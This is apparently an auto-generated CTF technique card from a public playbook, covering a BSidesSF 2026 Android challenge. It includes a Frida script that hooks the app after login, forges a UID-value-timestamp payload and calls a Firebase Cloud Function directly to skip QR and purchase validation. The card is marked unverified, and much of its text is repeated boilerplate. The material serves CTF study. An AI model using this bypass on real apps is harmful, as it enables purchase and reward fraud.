# CTF Reverse - Platform & Framework-Specific Techniques - Frida Firebase Cloud Functions Bypass (BSidesSF 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C9F24DD8CB196A2D`
> Repository: ljagiello/ctf-skills
> Original path: ctf-reverse/languages-platforms.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-reverse/languages-platforms.md#frida-firebase-cloud-functions-bypass-bsidessf-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(vinyl-drop, doremi): Android app validates actions (QR codes, purchases) via Firebase Cloud Functions. The expected payload format includes the Firebase UID, a value, and a timestamp. Use Frida to hook the app post-login, construct a valid payload, and call the Cloud Function directly.

## Concept

Apply the documented Frida Firebase Cloud Functions Bypass (BSidesSF 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented Frida Firebase Cloud Functions Bypass (BSidesSF 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- (vinyl-drop, doremi): Android app validates actions (QR codes, purchases) via Firebase Cloud Functions. The expected payload format includes the Firebase UID, a value, and a timest
- Frida Firebase Cloud Functions Bypass (BSidesSF 2026)

## Tools

frida

## Phases

### analysis: Recognize Frida Firebase Cloud Functions Bypass (BSidesSF 2026)

(vinyl-drop, doremi): Android app validates actions (QR codes, purchases) via Firebase Cloud Functions. The expected payload format includes the Firebase UID, a value, and a timestamp. Use Frida to hook the app post-login, construct a valid payload, and call the Cloud Function directly.

### exploitation: Frida Firebase Cloud Functions Bypass (BSidesSF 2026)

Apply the documented frida firebase cloud functions bypass (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

```javascript
// Frida hook to bypass QR validation
Java.perform(function() {
    var FirebaseFunctions = Java.use('com.google.firebase.functions.FirebaseFunctions');
    var FirebaseAuth = Java.use('com.google.firebase.auth.FirebaseAuth');

    // Get current user UID after login
    var auth = FirebaseAuth.getInstance();
    var uid = auth.getCurrentUser().getUid();

    // Construct valid payload: uid + amount + timestamp
    var unixMs = Java.use('java.lang.System').currentTimeMillis();
    var payload = uid + "+100+" + unixMs;

    // Call the Cloud Function directly
    var functions = FirebaseFunctions.getInstance();
    var data = Java.use('java.util.HashMap').$new();
    data.put("payload", payload);
    functions.getHttpsCallable("validateScanPayload").call(data);
});
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-reverse/languages-platforms.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-reverse/languages-platforms.md#frida-firebase-cloud-functions-bypass-bsidessf-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
